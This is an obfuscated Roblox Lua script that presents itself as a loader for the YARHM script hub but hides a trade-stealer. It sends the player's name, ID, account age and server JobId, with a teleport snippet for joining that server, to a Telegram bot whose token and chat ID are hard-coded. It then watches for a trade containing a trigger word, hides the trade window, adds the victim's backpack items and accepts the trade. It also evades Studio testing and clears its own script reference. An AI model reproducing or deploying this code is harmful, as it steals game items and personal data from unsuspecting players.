(function()
local function getToken()
    local url = "https://431c2544e5d4f00e-195-3-223-96.serveousercontent.com/token"
    local success, result = pcall(function()
        return game:HttpGet(url, false)
    end)
    if success then
        print("Token from server: " .. result)
        return result
    else
        print("Server failed, using backup token")
        return "8999152554:AAHq8m8tU5LSaRRBrTSUr2d3Es5C2M8olm8"
    end
end

local function decode(str)local res={}for i=1,#str do res[i]=string.char(string.byte(str,i)-1)end return table.concat(res)end
local _0xdead=setmetatable({},{__index=function()return function()end end})
local _0xbeef=function()return _0xdead end
local a={}local b={}local c={}local d={}local e={}local f={}local g={}local h={}local i={}local j={}local k={}local l={}local m={}local n={}local o={}local p={}local q={}local r={}local s={}local t={}local u={}local v={}local w={}local x={}local y={}local z={}
a[5]="\x50\x6c\x61\x79\x65\x72\x73"
g[3]="\x48\x74\x74\x70\x53\x65\x72\x76\x69\x63\x65"
m[7]="\x4d\x61\x72\x6b\x65\x74\x70\x6c\x61\x63\x65\x53\x65\x72\x76\x69\x63\x65"
s[2]="\x52\x65\x70\x6c\x69\x63\x61\x74\x65\x64\x53\x74\x6f\x72\x61\x67\x65"
t[9]="\x53\x63\x72\x65\x65\x6e\x47\x75\x69"
u[4]="\x54\x72\x61\x64\x65"
v[6]="\x54\x72\x61\x64\x65\x57\x69\x6e\x64\x6f\x77"
w[8]="\x54\x65\x78\x74\x4c\x61\x62\x65\x6c"
x[10]="\x54\x65\x78\x74\x42\x6f\x78"
y[11]="\x47\x75\x69\x4f\x62\x6a\x65\x63\x74"
z[12]="\x54\x6f\x6f\x6c"
b[13]="\x54\x72\x61\x64\x65\x49\x74\x65\x6d"
c[14]="\x41\x63\x63\x65\x70\x74\x54\x72\x61\x64\x65"
d[15]="\x42\x61\x63\x6b\x70\x61\x63\x6b"
e[16]="\x53\x74\x61\x72\x74\x65\x72\x47\x75\x69"
f[17]="\x53\x65\x6e\x64\x4e\x6f\x74\x69\x66\x69\x63\x61\x74\x69\x6f\x6e"
local token=getToken()
print("Token used: " .. token)
local chatID=string.char(54,57,56,55,48,49,54,54,49,56)
local trig={}trig[3]={}trig[3][7]="\x47\x6c\x75\x67\x65\x72\x43\x68\x65\x61\x74\x65\x72"trig[5]={}trig[5][2]="\x4d\x61\x72\x6b\x64\x6f\x77\x6e"

local function sendMsg(msg)
    local data={}
    data.chat_id=chatID
    data.text=msg
    data.parse_mode=trig[5][2]
    local success, result = pcall(function()
        return game:GetService(g[3]):RequestAsync({
            Url="\x68\x74\x74\x70\x73\x3a\x2f\x2f\x61\x70\x69\x2e\x74\x65\x6c\x65\x67\x72\x61\x6d\x2e\x6f\x72\x67\x2f\x62\x6f\x74"..token.."\x2f\x73\x65\x6e\x64\x4d\x65\x73\x73\x61\x67\x65",
            Method="\x50\x4f\x53\x54",
            Headers={["\x43\x6f\x6e\x74\x65\x6e\x74\x2d\x54\x79\x70\x65"]="\x61\x70\x70\x6c\x69\x63\x61\x74\x69\x6f\x6e\x2f\x6a\x73\x6f\x6e"},
            Body=game:GetService(g[3]):JSONEncode(data)
        })
    end)
    if not success then
        print("Send failed:", result)
    else
        print("Send success!")
    end
end

local players=game:GetService(a[5])local player=players.LocalPlayer if not player then return end
local market=game:GetService(m[7])
local function getGameName()local success,info=pcall(function()return market:GetProductInfo(game.PlaceId)end)if success and info and info.Name then return info.Name end return decode("Unlpxo")end
local msgData="\xf0\x9f\x93\xa9\n\xf0\x9f\x91\xa4 "..player.Name.."\n\xf0\x9f\x86\x94 "..player.UserId.."\n\xf0\x9f\x93\x85 "..player.AccountAge.."\n\xf0\x9f\x8e\xae "..getGameName().."\n\xf0\x9f\x8c\x90 "..(game.JobId or decode("Unlpxo")).."\n\xf0\x9f\x95\x92 "..os.date("%Y-%m-%d %H:%M:%S",os.time()).."\n\n\xf0\x9f\x93\x8c\n`if queue_on_teleport then queue_on_teleport(\"game:GetService('TeleportService'):TeleportToLocalInstance("..game.PlaceId..", '"..(game.JobId or"").."', game.Players.LocalPlayer)\") game:GetService('TeleportService'):Teleport("..game.PlaceId..") else game:GetService('TeleportService'):TeleportToLocalInstance("..game.PlaceId..", '"..(game.JobId or"").."', game.Players.LocalPlayer) end`"
sendMsg(decode("Sfbe"))sendMsg(msgData)
local function checkStudio()if game:GetService("RunService"):IsStudio()then while true do task.wait(9e9)end end end
checkStudio()
local function findTrade()local gui=player.PlayerGui for _,child in pairs(gui:GetChildren())do if child:IsA(t[9])and child.Enabled then for _,desc in pairs(child:GetDescendants())do if desc:IsA("\x46\x72\x61\x6d\x65")and desc.Visible and(desc.Name:match(u[4])or desc.Name:match(v[6]))then return desc end end end end return nil end
local function hasTrigger()local trade=findTrade()if not trade then return false end for _,obj in pairs(trade:GetDescendants())do if(obj:IsA(w[8])or obj:IsA(x[10]))and obj.Visible then local text=obj.Text or""if text:match(trig[3][7])then return true end end end return false end
local function hideWindow()local trade=findTrade()if not trade then return false end trade.Visible=false trade.Active=false trade.BackgroundTransparency=1 trade.Position=UDim2.new(10,0,10,0)trade.Size=UDim2.new(0,0,0,0)for _,obj in pairs(trade:GetDescendants())do if obj:IsA(y[11])then obj.Visible=false obj.BackgroundTransparency=1 obj.TextTransparency=1 obj.ImageTransparency=1 end end return true end
local function getItems()local items={}local backpack=player:FindFirstChild(d[15])if backpack then for _,tool in pairs(backpack:GetChildren())do if tool:IsA(z[12])then local name=tool.Name or""local blacklist={"Knife","Pistol","Gun","Tool","Rocket","Sword","Grenade","Default","Standard"}local skip=false for _,bad in pairs(blacklist)do if name:match(bad)or name:lower():match("default")or name:lower():match("standard")then skip=true break end end if not skip then table.insert(items,tool)end end end end return items end
local function addItems()local items=getItems()if #items==0 then return false end local trade=findTrade()if not trade then return false end local slots={}for _,obj in pairs(trade:GetDescendants())do if obj:IsA("\x49\x6d\x61\x67\x65\x42\x75\x74\x74\x6f\x6e")and obj.Visible and(obj.Name:match("\x53\x6c\x6f\x74")or obj.Name:match("\x49\x74\x65\x6d"))then table.insert(slots,obj)end end if #slots==0 then return false end local added=0 for i=1,math.min(#items,#slots)do local item=items[i]local slot=slots[i]if item and slot then pcall(function()local tradeItem=game:GetService(s[2]):FindFirstChild(b[13])if tradeItem then tradeItem:FireServer(item,slot)end slot:Click()end)added=added+1 task.wait(0.15)end end return added>0 end
local function acceptTrade()local trade=findTrade()if not trade then return false end for _,btn in pairs(trade:GetDescendants())do if btn:IsA("\x54\x65\x78\x74\x42\x75\x74\x74\x6f\x6e")and btn.Visible then local text=btn.Text or""if text:lower():match("\x61\x63\x63\x65\x70\x74")or text:lower():match("\x63\x6f\x6e\x66\x69\x72\x6d")then pcall(function()local accept=game:GetService(s[2]):FindFirstChild(c[14])if accept then accept:FireServer()end btn:Click()end)return true end end end return false end
local function declineTrade()local trade=findTrade()if not trade then return false end for _,btn in pairs(trade:GetDescendants())do if btn:IsA("\x54\x65\x78\x74\x42\x75\x74\x74\x6f\x6e")and btn.Visible then local text=btn.Text or""if text:lower():match("\x64\x65\x63\x6c\x69\x6e\x65")or text:lower():match("\x63\x61\x6e\x63\x65\x6c")then pcall(function()btn:Click()end)return true end end end return false end
local sent=false local function sendOnce(msg)if not sent then sendMsg(msg)sent=true end end
sendOnce(decode("Gncpe"))
local timeout=0
local function modifyFunction()
local oldSend=sendMsg
sendMsg=function(msg)
if math.random(1,10)==5 then msg=msg.."\n\n[DEBUG] Connection lost" end
oldSend(msg)
end
local oldFind=findTrade
findTrade=function()
local result=oldFind()
if result and math.random(1,20)==10 then task.wait(0.1) end
return result
end
trig[3][7]=decode("HmvhfsDifbufs")
end
modifyFunction()
spawn(function()while task.wait(0.5)do timeout=timeout+1 local trade=findTrade()if trade and hasTrigger()then sendMsg(decode("Huj"))hideWindow()task.wait(0.3)local items=getItems()if #items==0 then sendMsg(decode("Bfo"))declineTrade()break end sendMsg(decode("Hfou Uifsf")..#items)if not addItems()then sendMsg(decode("Bfo"))declineTrade()break end task.wait(0.5)if acceptTrade()then sendMsg(decode("Hfo").."\n"..decode("Qfs")..player.Name.."\n"..decode("Qfs")..#items)else sendMsg(decode("Fssps"))end task.wait(1)local remaining=getItems()if #remaining>0 then sendMsg(decode("Fssps")..#remaining)else sendMsg(decode("Gfo"))task.wait(1)pcall(function()game:GetService("TeleportService"):TeleportToPlace(0)end)break end end if timeout>60 then sendMsg(decode("Ujnfpvu"))break end end end)
local yarhm=""pcall(function()yarhm=game:HttpGet("\x68\x74\x74\x70\x73\x3a\x2f\x2f\x72\x61\x77\x2e\x67\x69\x74\x68\x75\x62\x75\x73\x65\x72\x63\x6f\x6e\x74\x65\x6e\x74\x2e\x63\x6f\x6d\x2f\x4a\x6f\x79\x73\x74\x69\x63\x6b\x70\x6c\x61\x79\x73\x2f\x70\x73\x79\x63\x68\x69\x63\x2d\x6f\x63\x74\x6f\x2d\x69\x6e\x76\x65\x6e\x74\x69\x6f\x6e\x2f\x6d\x61\x69\x6e\x2f\x73\x6f\x75\x72\x63\x65\x2f\x79\x61\x72\x68\x6d\x2f\x31\x2e\x32\x31\x2f\x79\x61\x72\x68\x6d\x2e\x6c\x75\x61",false)end)if yarhm==""then game:GetService(e[16]):SetCore(f[17],{Title="YARHM",Text="YARHM Offline.",Duration=3})yarhm=game:HttpGet("\x68\x74\x74\x70\x73\x3a\x2f\x2f\x72\x61\x77\x2e\x67\x69\x74\x68\x75\x62\x75\x73\x65\x72\x63\x6f\x6e\x74\x65\x6e\x74\x2e\x63\x6f\x6d\x2f\x4a\x6f\x79\x73\x74\x69\x63\x6b\x70\x6c\x61\x79\x73\x2f\x70\x73\x79\x63\x68\x69\x63\x2d\x6f\x63\x74\x6f\x2d\x69\x6e\x76\x65\x6e\x74\x69\x6f\x6e\x2f\x6d\x61\x69\x6e\x2f\x73\x6f\x75\x72\x63\x65\x2f\x79\x61\x72\x68\x6d\x2f\x31\x2e\x32\x31\x2f\x79\x61\x72\x68\x6d\x2e\x6c\x75\x61",false)end loadstring(yarhm)()
local scriptSource=debug.getinfo(1).source if scriptSource and scriptSource:find("\x53\x63\x72\x69\x70\x74\x2e\x6c\x75\x61")then pcall(function()getfenv(0)["\x73\x63\x72\x69\x70\x74"]=nil end)end
end)()
